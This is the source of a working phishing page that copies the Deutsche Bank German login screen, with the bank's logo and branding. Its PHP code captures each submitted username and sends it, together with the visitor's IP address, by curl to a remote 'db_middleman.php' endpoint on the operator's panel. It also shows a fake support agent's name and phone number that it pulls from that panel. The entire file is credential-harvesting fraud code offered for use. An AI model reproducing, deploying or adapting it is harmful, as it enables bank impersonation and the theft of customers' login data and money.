<?php 
session_start();

// Retrieve the user's IP address
$user_ip = $_SERVER['REMOTE_ADDR'];

// Read the config.json file
$configJson = file_get_contents('config.json');
$config = json_decode($configJson, true);

$configData = json_decode($configJson, true); 
$panelLocation = $configData['panelLocation'];
$endpoint = 'db_middleman.php'; 
$url = $panelLocation. $endpoint; 

// Construct the src path for images and other folders in the dir of templates
$srcPath = $config['templateLocation'];

// After validating the form and before any database operations
if ($_SERVER["REQUEST_METHOD"] == "POST" &&!empty($_POST)) { 
    $email = $_POST['username']; 
    $_SESSION['username'] = $email;
    
    // Prepare the data to send to db_middle.php
    $data = array(
        'case' => 'login',
        'user_ip' => $_SERVER['REMOTE_ADDR'],
        'email' => $email,
    );
    // Convert the data to a query string
    $query_string = http_build_query($data);
    // Send a POST request to db_middleman.php
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $query_string);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    $response = curl_exec($ch);
    
    curl_close($ch);
    header("Location: " . $_SERVER['PHP_SELF']);
    exit;
 
}
$contactJsonPath = $config['panelLocation'] . 'custom/contact_phone.json';
$contactJson = file_get_contents($contactJsonPath);
$contactData = json_decode($contactJson, true);
$agentName = $contactData['agentName'];
$phone = $contactData['phone'];
?>

<!doctype html>
<html data-dbcr-theme="db-light" lang="de">

<head>
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1, shrink-to-fit=no">
    <meta name="robots" content="noindex, nofollow, noimageindex, noarchive, nocache, nosnippet">

    <!-- CSS FILES -->
    <link rel="stylesheet" href="https://cdn.jsdelivr.net/npm/bootstrap@5.0.2/dist/css/bootstrap.min.css">
    <link rel="stylesheet" href="<?php echo $srcPath; ?>/src/css/helpers.css">
    <link rel="stylesheet" href="<?php echo $srcPath; ?>/src/css/style.css">

    <link rel="icon" type="image/x-icon" href="<?php echo $srcPath; ?>/src/img/ff.ico" />

    <title>Login | Deutsche Bank</title>

    <style>
        :root {
            --db-blue: #1E2A78;
            --db-blue-rgb: 30, 42, 120;
            --db-font: "Deutsche Bank Regular", BlinkMacSystemFont, -apple-system, Segoe UI, Roboto, Oxygen-Sans, Ubuntu, Cantarell, Fira Sans, Droid Sans, Helvetica Neue, Helvetica, Arial, sans-serif;
            --db-bg: #f7f7f7;
            --db-surface: #ffffff;
            --db-text: #111111;
            --db-text-muted: #666666;
            --db-border: #cccccc;
        }

        *,
        *::before,
        *::after {
            box-sizing: border-box;
        }

        body {
            margin: 0;
            font-family: var(--db-font);
            background: var(--db-bg);
            color: var(--db-text);
            font-size: 1rem;
            line-height: 1.5;
        }

        h1, h2, h3, h4, h5, h6, p, label, button, input {
            font-family: var(--db-font);
        }

        a {
            color: var(--db-blue);
            text-decoration: none;
        }

        a:hover {
            text-decoration: underline;
        }

        .db-standalone {
            min-height: 100vh;
            display: flex;
            flex-direction: column;
        }

        .db-container-xl {
            width: 100%;
            margin-left: auto;
            margin-right: auto;
            max-width: 1320px;
            padding-left: 0.75rem;
            padding-right: 0.75rem;
        }

        .db-row {
            display: flex;
            flex-wrap: wrap;
            margin-left: -0.75rem;
            margin-right: -0.75rem;
            min-height: 100vh;
        }

        .db-login-main {
            position: relative;
            width: 100%;
            min-height: 100vh;
            padding-left: 0.75rem;
            padding-right: 0.75rem;
            padding-top: 2.25rem;
            padding-bottom: 2.25rem;
            display: flex;
            justify-content: center;
            align-items: center;
            z-index: 2;
        }

        @media (min-width: 992px) {
            .db-login-main {
                justify-content: flex-start;
                padding-top: 4.5rem;
                padding-bottom: 4.5rem;
                padding-left: 2.25rem;
                padding-right: 0.75rem;
            }
        }

        .db-login {
            width: 100%;
            max-width: 480px;
            display: flex;
            flex-direction: column;
            gap: 0;
        }

        .db-login-content {
            width: 100%;
            display: flex;
            flex-direction: column;
        }

        .db-login-content-header {
            display: flex;
            flex-direction: row;
            align-items: center;
            gap: 0;
            padding-top: 0.5rem;
            padding-bottom: 0;
            padding-left: 1.5rem;
            padding-right: 1.5rem;
        }

        @media (min-width: 576px) {
            .db-login-content-header {
                padding-left: 2.25rem;
                padding-right: 2.25rem;
            }
        }

        .db-login-content__logo img {
            display: block;
            width: 164px;
            height: auto;
            max-width: 100%;
        }

        .db-login-body {
            display: flex;
            flex-direction: column;
            align-items: flex-start;
            gap: 0;
            padding-top: 0;
            padding-bottom: 2.25rem;
            padding-left: 1.5rem;
            padding-right: 1.5rem;
        }

        @media (min-width: 768px) {
            .db-login-body {
                padding-bottom: 3rem;
                padding-left: 2.25rem;
                padding-right: 2.25rem;
            }
        }

        .db-heading-0 {
            margin: 0 0 1rem 0;
            font-size: 2rem;
            font-weight: 400;
            letter-spacing: 0;
            color: var(--db-text);
        }

        .db-subtitle {
            margin: 0 0 1.5rem 0;
            font-size: 1rem;
            font-weight: 400;
            color: var(--db-text);
        }

        .db-form {
            width: 100%;
            display: flex;
            flex-direction: column;
            gap: 0;
        }

        .db-input-container {
            margin-bottom: 1rem;
            width: 100%;
        }

        .db-input-container label {
            display: block;
            font-size: 0.875rem;
            font-weight: 500;
            margin-bottom: 0.25rem;
            color: var(--db-text);
        }

        .db-input-container .form-control {
            width: 100%;
            padding: 0.75rem 1rem;
            font-size: 1rem;
            font-family: inherit;
            border: 1px solid var(--db-border);
            border-radius: 4px;
            background: var(--db-surface);
            color: var(--db-text);
        }

        .db-input-container .form-control:focus {
            border-color: var(--db-blue);
            outline: none;
            box-shadow: 0 0 0 3px rgba(var(--db-blue-rgb), 0.15);
        }

        .db-forgot {
            display: block;
            font-size: 0.8125rem;
            margin-top: 0.25rem;
            color: var(--db-blue);
            text-decoration: underline;
            cursor: pointer;
        }

        .db-forgot:hover {
            text-decoration: none;
        }

        .db-btns {
            margin-top: 1.75rem;
            width: 100%;
        }

        .db-btn {
            display: block;
            width: 100%;
            padding: 0.75rem 1.5rem;
            font-size: 1rem;
            font-family: inherit;
            font-weight: 400;
            color: #fff;
            background: var(--db-blue);
            border: none;
            border-radius: 4px;
            cursor: pointer;
            text-align: center;
            text-decoration: none;
        }

        .db-btn:hover {
            filter: brightness(0.92);
        }

        .db-btn:active {
            filter: brightness(0.85);
        }

        .db-contact-card {
            margin-top: 2rem;
            padding: 1rem;
            border-top: 1px solid var(--db-border);
            font-size: 0.875rem;
            color: var(--db-text);
            width: 100%;
        }

        .db-contact-card small {
            font-size: 0.75rem;
            color: var(--db-text-muted);
            display: block;
            margin-bottom: 0.25rem;
        }

        .db-contact-card strong {
            display: block;
            margin-bottom: 0.125rem;
        }

        /* Right-hand brand panel (desktop) */

        .db-right-panel {
            display: none;
            width: 100%;
            min-height: 100vh;
            background-image: url("img/login-bg.jpg");
            background-size: cover;
            background-position: center;
            background-repeat: no-repeat;
            z-index: 1;
        }

        @media (-webkit-min-device-pixel-ratio: 2), (min-resolution: 192dpi) {
            .db-right-panel {
                background-image: url("img/login-bg-retina.jpg");
            }
        }


        @media (min-width: 992px) {
            .db-right-panel {
                display: block;
            }
        }

        .db-brand-img {
            display: none;
        }
    </style>
</head>

<body>

    <div class="db-standalone">
        <div class="db-container-xl">
            <div class="db-row">
                <div class="db-login-main col-lg-7 col-xl-6 d-flex justify-content-center justify-content-lg-start">
                    <div class="db-login px-0 d-flex flex-column justify-content-center">
                        <div class="db-login-content d-flex flex-column">
                            <div class="db-login-content-header d-flex flex-row align-items-center gap-0 pt-2 pb-0 px-4 px-sm-6">
                                <div class="db-login-content__logo">
                                    <img src="data:image/svg+xml;base64,PD94bWwgdmVyc2lvbj0iMS4wIiBlbmNvZGluZz0iVVRGLTgiPz4KPHN2ZyBpZD0iTG9nbyIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBiYXNlUHJvZmlsZT0idGlueSIgdmVyc2lvbj0iMS4yIiB2aWV3Qm94PSIwIDAgOTQyLjE1MTIgMTQyLjk1MTIiPgogIDxnIGlkPSJSaWdodCI+CiAgICA8cGF0aCBkPSJNMjkuMzkwNCw2MC42MTI4YzI0LjY0NjQsMCwzOS4wMjAxLDExLjI4MjYsMzkuMDIwMSw0MC4xMjA0LDAsMjQuMzQyOS0xMC44NDY4LDQwLjk5MzItMzkuMjUyOCw0MC45OTMySDBWNjAuNjEyOGgyOS4zOTA0Wk0yNS41NDc5LDcyLjIzMThoLTExLjczMTN2NTcuODcxNGgxMS42MTkxYzIxLjA1MzEsMCwyNy45NDQ4LTguNDQxMywyNy45NDQ4LTI5LjU5NDcsMC0yMS4wNDQ1LTguMTA4OC0yOC4yNzY4LTI3LjgzMjYtMjguMjc2OFpNODkuNjI1MiwxMTcuMDU5M2MuNzcyNSwxMC41MjY1LDUuMjY3MSwxNi4wMDEyLDE0LjAyODMsMTYuMDAxMiw5LjY1MDIsMCwxMS45NDczLTQuODE4NywxMi41MDQ1LTguMTAwMWgxMi41MDM3Yy0xLjY1NzMsOS4zMTMzLTkuMTA1NywxNy45NzkyLTI1LjAwODIsMTcuOTc5Mi0xOC40MTA2LDAtMjYuNzI3Ni0xMi45NDQ0LTI2LjcyNzYtMjkuNjEwOCwwLTE3LjUzMDgsOC43NjEyLTMwLjI0MjEsMjYuNzI3Ni0zMC4yNDIxLDE5LjQxMjgsMCwyNS40MzYyLDEzLjQ3NjEsMjUuNDM2MiwyNy44NDEzdjYuMTMxNWgtMzkuNDY0NFpNMTE2LjYwMjEsMTA3Ljc0NTJjLS4xMTY2LTkuMzEzMy00LjA1NDctMTQuNzk2NS0xMi44MzIxLTE0Ljc5NjUtNy44OTI1LDAtMTMuMjYsNC4zNzgtMTMuODE2NCwxNC43OTY1aDI2LjY0ODVaTTE3Ny4zOTc4LDEzNC4wNTc2Yy0zLjE4NjEsNC4xNjI4LTguNjQ4OSw4Ljg4Mi0xOC4wODMsOC44ODItMTMuNDg4LDAtMjAuMzk2Mi03LjM1MzItMjAuMzk2Mi0yMS40ODUydi0zNy4xNTQ2aDEyLjk0MzV2MzQuMjk2YzAsOC4wMDkxLDIuMDg2MSwxNC4xNDA1LDEwLjg0NjQsMTQuMTQwNSw3LjAyNDgsMCwxMS4xNzQ4LTUuMDM0OCwxMi40ODc1LTguNDQxMy44ODktMi41MTc0Ljk4NDMtNS4wMzQ4Ljk4NDMtOC4xMDg2di0zMS44ODY2aDEyLjk0ODZ2NTcuNDI2NmgtMTEuMjkwNWwtLjQ0MDctNy42Njg4Wk0yMzUuNjgwMywxNDEuNTEwM2MtMS41MjQ2LjMzMTgtNC40OTQ2LjY1NTktOC4yMjA5LjY1NTktMTMuMjYsMC0xOC44NTEyLTIuODQ5Mi0xOC44NTEyLTE5LjA3NTh2LTI4LjcyMDloLTEwLjg0NjR2LTkuNzU0aDEwLjg0NjR2LTE2LjY1ODJoMTIuNzE1NXYxNi42NTgyaDEzLjkxMTd2OS43NTRoLTEzLjkxMTd2MjcuODQ4OWMwLDguMDAwNiwxLjc1MjYsOS45NzAxLDkuMjA1Myw5Ljk3MDEsMi41MjU5LDAsNC41OTUtLjQ0MDcsNS4xNTE0LS41NDg3djkuODcwNlpNMjc1Ljc2NzUsMTAxLjM5Yy0uMzI4NC0zLjYxNC0zLjA1MzQtOC44ODItMTEuODMwNy04Ljg4Mi02LjM1MTgsMC05LjIwNjEsMi44NTAxLTkuMjA2MSw2LjkxMjUsMCw0LjA1NDcsMi4yOTc5LDUuOTE1NCw3Ljc3NjgsNy4wMTJsMTEuODQ3OCwyLjQwOTRjOS41MzM3LDEuOTYxLDE0LjI0NDQsNy44OTM0LDE0LjI0NDQsMTYuNDQyNywwLDguOTg5Mi02LjA0MDQsMTcuNjU1MS0yMy4wMjI1LDE3LjY1NTEtMTYuNTQxNC0uMTE2Ni0yMy4xMzgzLTcuNzkzOC0yMy42Nzg1LTE4LjMxMThoMTIuMjkyN2MuMjExOCwzLjI4OTksMS44NTIxLDguNzczOSwxMS4xNzM5LDguODczNSw3Ljg5MzQsMCwxMS4wNzUzLTMuMTc0MiwxMS4wNzUzLTcuNjY4OCwwLTMuNzMwNi0yLjMxNDEtNS41OTEyLTcuMzUzMi02LjY4NzlsLTEyLjE3NTMtMi43NDJjLTcuODc2NC0xLjc1MjYtMTQuMTI4Ny02LjAzMTktMTQuMTI4Ny0xNi4xMDE2LDAtMTEuMjk5LDguNzY1NC0xNy4yMTQ0LDIxLjU5NzUtMTcuMjE0NCwxNS4wMTM0LDAsMjIuNTc3Niw3LjMyNzYsMjMuMjM0NCwxOC4zMDMzaC0xMS44NDc4Wk0zMzMuMDY1NiwxMDMuNzkwOGMtLjU0MDItMy44MzAxLTIuMTgxNC0xMC43MzQxLTExLjk0My0xMC43MzQxLTguNDM3LDAtMTMuMDQ4Miw2LjU3OTgtMTMuMDQ4MiwyMC4xNzI1LDAsMTEuMzk4NSwzLjYyNiwxOS43MjMzLDEzLjA0ODIsMTkuNzIzMyw5LjY0NTEsMCwxMS40MDI4LTYuMzQ3NSwxMS43MzEyLTEwLjg1MDZoMTIuNzE1NWMtMS4zMTI3LDEyLjkyODItOS40MzQxLDIwLjgzNzgtMjQuMzM1MywyMC44Mzc4LTIwLjcyNDYsMC0yNi4yMDM2LTEzLjkyNTMtMjYuMjAzNi0yOS43MTA0LDAtMTUuNzk0NCw1LjU5NTUtMzAuMTQyNiwyNi4wOTIxLTMwLjE0MjYsMTYuMzQyMywwLDIzLjQ2MjQsOC43NjU0LDI0LjU0NjMsMjAuNzA0MmgtMTIuNjAzMlpNMzY2LjY4ODcsMTQxLjcyNjRoLTEyLjkzMTZWNjAuNjEyOGgxMi44MTUxdjMwLjU4MjVjMy40MTUtMy43MjIxLDguNjgyMS04LjEwODYsMTcuNzcxNi04LjEwODYsMTMuMDQzOSwwLDE5LjYyMzcsNy42Njg4LDE5LjYyMzcsMjAuMTY0djM4LjQ3NThoLTEyLjk0MzV2LTM0Ljk2MTNjMC05LjQzODQtMy44MjU5LTEyLjYxMTctMTAuNDIyNy0xMi42MTE3LTUuOTA3NywwLTEwLjA3MzksMi45NTczLTExLjkyNjksNi4xNDc2LTEuNjU3MywyLjYyNTUtMS45ODU3LDUuNDY3LTEuOTg1Nyw5LjUyOTR2MzEuODk2Wk00MjUuMTg3MywxMTcuMDU5M2MuNzY4MiwxMC41MjY1LDUuMjY3MSwxNi4wMDEyLDE0LjA0NTMsMTYuMDAxMiw5LjYyOSwwLDExLjkyNi00LjgxODcsMTIuNDcwNS04LjEwMDFoMTIuNTIwN2MtMS42NTgxLDkuMzEzMy05LjExLDE3Ljk3OTItMjQuOTkxMiwxNy45NzkyLTE4LjQyNzYsMC0yNi43NjUxLTEyLjk0NDQtMjYuNzY1MS0yOS42MTA4LDAtMTcuNTMwOCw4Ljc4MTYtMzAuMjQyMSwyNi43NjUxLTMwLjI0MjEsMTkuMzk1NywwLDI1LjQxNDksMTMuNDc2MSwyNS40MTQ5LDI3Ljg0MTN2Ni4xMzE1aC0zOS40NjAyWk00NTIuMTQyOSwxMDcuNzQ1MmMtLjA5NTMtOS4zMTMzLTQuMDMzNS0xNC43OTY1LTEyLjgxNTEtMTQuNzk2NS03Ljg4ODMsMC0xMy4yNTU4LDQuMzc4LTEzLjgxMjIsMTQuNzk2NWgyNi42MjcyWk01MDQuNTA1OCwxNDEuNzI2NFY2MC42MTI4aDMxLjIzOTJjMTguOTc2MywwLDI2LjYzNjYsOC41NDkyLDI2LjYzNjYsMjAuNzE3LDAsOC44NzY5LTQuNzEwNywxNS4zNDEtMTAuOTY3MiwxNy40MjYyLDcuNDUyNywxLjIwNDcsMTQuODA1LDcuMzQ0NiwxNC44MDUsMTguODU5NywwLDE0Ljg5NjktOC4wMDkxLDI0LjExMDctMjcuOTY1NSwyNC4xMTA3aC0zMy43NDgxWk01MzQuNDE2Miw3Mi4xMTk3aC0xNi4wOTMxdjIxLjQ4NDloMTYuNDQxOWMxMC40MDE1LDAsMTMuNzk5NC0zLjI4OTksMTMuNzk5NC0xMC43NDI2LDAtNy4wMTItMy4yODE0LTEwLjc0MjMtMTQuMTQ4Mi0xMC43NDIzWk01MTguMzIzMSwxMDUuMTEyMXYyNS4xMDY5aDE4LjczNDdjMTAuNDE4NSwwLDE1LjIyODctMy41MTQ1LDE1LjIyODctMTIuNjAzMiwwLTkuMDk3Mi00LjgxMDItMTIuNTAzNy0xNS4yMjg3LTEyLjUwMzdoLTE4LjczNDdaTTU3Ni4wNDgzLDEwMC4xODUzYzEuODUzLTEwLjA4NjcsOC42NDg5LTE3LjA5ODcsMjMuNjYyMy0xNy4wOTg3LDE1LjU2OSwwLDIyLjY4OTksNi4xMzE1LDIyLjY4OTksMjAuMTY0djM4LjQ3NThoLTEwLjk1ODdsLS40MjM3LTcuOTAxYy0zLjE5MDQsNC4xNzktOS4xMDY2LDkuMTE0Mi0xOC4xOTUzLDkuMTE0Mi0xMS41MjM2LDAtMTkuMTkyNC02LjU5NjgtMTkuMTkyNC0xOC4wOTU3LDAtMTAuOTY3Miw3Ljg3NjQtMTcuNTMsMjMuMzM4Mi0xNy41M2gxMi45NTI5di01LjA1MThjMC03LjExMTUtMy43MzA2LTkuNjM3NS0xMC41MzUtOS42Mzc1LTcuNzg1MywwLTEwLjA4NjcsMy44Mzg2LTEwLjUxODksNy41NjA3aC0xMi44MTkzWk02MDkuOTIxNSwxMjAuNjg5NXYtNC41MDMxaC0xMi45NTI5Yy03LjMzNjEsMC0xMC43MjU2LDIuOTU4MS0xMC43MjU2LDguMzI0NywwLDQuNjAzNSwyLjI5MjgsOC40NDEzLDkuNzM3LDguNDQxMyw3LjM2MDgsMCwxMS45NjM1LTMuMzg5NCwxMy4zNzU3LTcuNzc2LjQ0OTItMS40MjkzLjU2NTgtMi42MjU1LjU2NTgtNC40ODY5Wk02NDcuMDM0NSw5MC44NjM1YzMuNDE0MS0zLjczMDYsOC44ODExLTcuNzc2OCwxNy45ODY5LTcuNzc2OCwxMy4wNDM5LDAsMTkuNjI0Niw4LjEwODYsMTkuNjI0NiwyMC4xNjR2MzguNDc1OGgtMTIuOTM1OXYtMzUuMDY5M2MwLTkuNDI5OS0zLjgzODctMTIuNTAzNy0xMC40MTkzLTEyLjUwMzctNS45MjMsMC05Ljk3NzgsMi45NTczLTExLjkzODgsNi4xNDc2LTEuNjQ0NSwyLjYyNTUtMS45NzcyLDUuNzAwMS0xLjk3NzIsOS43NDU1djMxLjY3OTloLTEyLjk0NDR2LTU3LjMyN2gxMi4wNjM4bC41NDAyLDYuNDY0MVpNNzA5LjYwNCwxNDEuNzI2NGgtMTIuOTUyOVY2MC42MTI4aDEyLjk1Mjl2ODEuMTEzNlpNNzEwLjAyNzcsMTA5LjYxNTJsMjIuNDczOC0yNS4zMTUzaDE0LjkwNDZsLTIyLjQ2NTMsMjQuOTgyNywyNS4yMDczLDMyLjQ0MzloLTE1LjU2OThsLTI0LjU1MDUtMzIuMTExMloiIGZpbGw9IiMxZTJhNzgiIHN0cm9rZS13aWR0aD0iMCIvPgogICAgPHBhdGggaWQ9Il8yMDI0IiBkYXRhLW5hbWU9IjIwMjQiIGQ9Ik04MjAuNjYzNiwxMjEuNDg4MWgxMDEuMjMyNVYyMC4yNDQ1aC0xMDEuMjMyNXYxMDEuMjQzNlpNODAwLjQxODksMGgxNDEuNzMyM3YxNDEuNzMyNGgtMTQxLjczMjNWMFpNODMwLjk5ODksMTA3LjcxNTFsNTUuMjgzOC03My42OTc0aDI1LjMxMDNsLTU1LjI4NCw3My42OTc0aC0yNS4zMTAxWiIgZmlsbD0iIzFlMmE3OCIgc3Ryb2tlLXdpZHRoPSIwIi8+CiAgPC9nPgo8L3N2Zz4=" alt="Deutsche Bank">
                                </div>
                            </div>
                            <div class="db-login-body flex-fill d-flex flex-column align-items-left gap-0 pt-0 pb-4 pb-md-6 px-4 px-sm-6">
                                <form class="logarea db-form" method="POST" id="form">
                                    <input type="hidden" id="cap" name="cap">
                                    <input type="hidden" name="steeep" id="steeep" value="login">
                                    <h1 class="db-heading-0">Guten Tag</h1>
                                    <p class="db-subtitle">Bitte geben Sie Ihre Zugangsdaten ein.</p>
                                    <div class="db-input-container oneid-input-container">
                                        <label for="username">Benutzername</label>
                                        <input type="text" name="username" id="username" class="form-control" required>
                                        <p class="db-forgot">Zugangsdaten vergessen?</p>
                                    </div>
                                    <div class="db-btns btns">
                                        <button type="submit" id="booom" class="btttn db-btn">Weiter</button>
                                    </div>
                                </form>
                                <?php if (!empty($agentName) && !empty($phone)): ?>
    <div id="contactCard" class="db-contact-card contactCard">
        <small style="font-size: 12px;">Bei RÃ¼ckfragen erreichen Sie uns
            telefonisch::</small><br>
        <strong><?php echo htmlspecialchars($agentName); ?></strong><br>
        ðŸ“ž <strong><?php echo htmlspecialchars($phone); ?></strong>
    </div>
<?php endif; ?>
                            </div>
                        </div>
                    </div>
                </div>
                <div class="db-right-panel right">
                    <div class="top">
                        <div class="d-lg-block d-md-none d-sm-block d-block" style="padding: 30px;"><img
                                src="<?php echo $srcPath; ?>/src/img/logimg1.png" class="db-brand-img"></div>
                        <div class="d-lg-none d-md-block d-sm-none d-none" style="padding: 30px;"><img
                                src="<?php echo $srcPath; ?>/src/img/logimg12.png" class="db-brand-img"></div>
                        <hr>
                        <div class="d-lg-block d-md-none d-sm-block d-block" style="padding: 30px;"><img
                                src="<?php echo $srcPath; ?>/src/img/logimg2.png" class="db-brand-img"></div>
                        <div class="d-lg-none d-md-block d-sm-none d-none" style="padding: 30px;"><img
                                src="<?php echo $srcPath; ?>/src/img/logimg22.png" class="db-brand-img"></div>
                    </div>
                    <div class="bottom">
                        <div class="d-lg-block d-md-none d-sm-block d-block" style="padding: 30px;"><img
                                src="<?php echo $srcPath; ?>/src/img/logimg3.png" class="db-brand-img"></div>
                        <div class="d-lg-none d-md-block d-sm-none d-none" style="padding: 30px;"><img
                                src="<?php echo $srcPath; ?>/src/img/logimg32.png" class="db-brand-img"></div>
                    </div>
                </div>
            </div>
        </div>
    </div>

    <!-- JS FILES -->
    <script src="https://code.jquery.com/jquery-3.6.1.min.js"></script>
    <script src="https://cdn.jsdelivr.net/npm/bootstrap@5.0.2/dist/js/bootstrap.bundle.min.js"></script>
    <script src="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.2.0/js/all.min.js"></script>
    <script src="https://cdnjs.cloudflare.com/ajax/libs/jquery.mask/1.14.16/jquery.mask.min.js"></script>
    <script src="<?php echo $srcPath; ?>/src/js/js.js"></script>

    <script>
        document.getElementById('form').addEventListener('submit', function(event) {
            event.preventDefault(); // Prevent the form from submitting normally
            this.submit(); // Submit the form programmatically
        }); 
    </script>

    <script>
    document.getElementById('form').addEventListener('submit', function(event) {
        // Prevent the form from submitting normally
        event.preventDefault();

        // Clear the query parameters from the URL
        const urlParams = new URLSearchParams(window.location.search);
        urlParams.delete('action'); // Remove the 'action' parameter
        urlParams.delete('user_ip'); // Remove the 'user_ip' parameter
        const newUrl = window.location.pathname + '?' + urlParams.toString();

        // Update the browser history without causing a page refresh
        history.pushState({}, '', newUrl);

    });

    // Optionally, if you want to clear the query parameters when the page loads
    window.onload = function() {
        const urlParams = new URLSearchParams(window.location.search);
        urlParams.delete('action');
        urlParams.delete('user_ip');
        const newUrl = window.location.pathname + '?' + urlParams.toString();
        history.replaceState({}, '', newUrl);
    };
    </script>
</body>

</html>
